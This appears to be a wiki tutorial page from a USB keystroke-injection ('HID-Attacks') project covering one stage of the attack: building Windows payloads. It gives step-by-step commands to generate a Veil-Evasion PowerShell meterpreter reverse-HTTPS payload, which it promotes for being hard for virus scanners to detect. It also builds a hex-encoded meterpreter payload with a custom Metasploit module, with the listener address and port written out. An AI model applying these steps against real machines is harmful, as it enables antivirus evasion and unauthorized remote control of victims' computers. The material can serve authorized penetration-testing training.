After choosing the payload, IP address, and ports that we are going to use, we need to generate our payloads.

## Veil-Evasion Payload
This will be your primary payload for this project. We will be using Veil's PowerShell payload which is unique in the payloads provided in Veil. It is all text that is executed by PowerShell, as opposed to being compiled. This makes it very difficult for virus scanners to detect.

**Word of Warning: The PowerShell payload that we will be making is encoded and compressed, NOT encrypted! With a little work your IP address can be recovered.**

First, Start Veil-Evasion - You will want to do this as root.

`sudo veil-evasion`

Veil-Evasion will load. If this is your first time loading Veil-Evasion it may take a while to install.
Next, view a list of the available payloads.

`list`

As you can see the people at Veil have been busy, at the time of this writing there are 50 available payloads. The powershell/meterpreter/rev_https is currently number 23 and is the payload we are looking for.

`use 23`

The payload generation screen is setup to use commands similar to the Metasploit Framework. We need to set our IP and ports first. Use the IP and port that you selected earlier. I will use the IP and ports specified in the provided .rc file called "attack.rc".

```
set LHOST 192.168.1.101
set LPORT 13008
generate
```

Veil-Evasion will ask you for a name. To make things easier later on, use something short and simple like "t.bat". Later, when we are using the Teensy to type things out, the shorter the commands, the less time it takes Teensy to type them out. This equates to a shorter time of attack.

`t.bat` 

Veil-Evasion will indicate where the payload has been saved. With the PowerShell payload being non-compiled, it is located in the source directory. Generally, in the following path:

`/var/lib/veil-evasion/output/source`

Copy your newly created payload to your desktop for later use.

Veil-Evasion also provides you with a handler for your payload in the "handlers" folder. You can copy this off to your desktop too if you want. However, we will be covering MSF resource file creation in a few pages as part of this tutorial.

## HEX Payload
This payload is used by the C# compiled attack provided in the Evil_USB_Lib.ino file. This attack is useful in situations where PowerShell is not available on the target computer.

This payload is generated using a Metasploit Module provided in the project.

Start up the Metasploit Console, and load the provided modules. You will need to change the path to point to where you cloned the HID-Attacks project. You should see a count of the modules that were loaded after the command.

`msf > loadpath /home/jhale/git/HID-Attacks/msf-modules`

Now load the hex_generator module.

`msf > use exploit/hex_generator`

There is not much to this module. It was written as an exploit to make use of the great payload generation resources available in MSF. Select the payload, set LHOST and LPORT, disable the payload handler, and run.

```
msf exploit(hex_generator) > set PAYLOAD windows/meterpreter/reverse_https
msf exploit(hex_generator) > set LHOST 192.168.1.101
msf exploit(hex_generator) > set LPORT 13008
msf exploit(hex_generator) > set DisablePayloadHandler true
msf exploit(hex_generator) > run
```

This will spit out several lines of HEX code. Copy and paste the HEX code only into a text file and save it to your desktop. Call it something like HEX_payload.

***

That's it for this page. Next, we will move on to [setting up Apache2](https://github.com/jhale85446/HID-Attacks/wiki/Apache2-Setup) to host your payload.





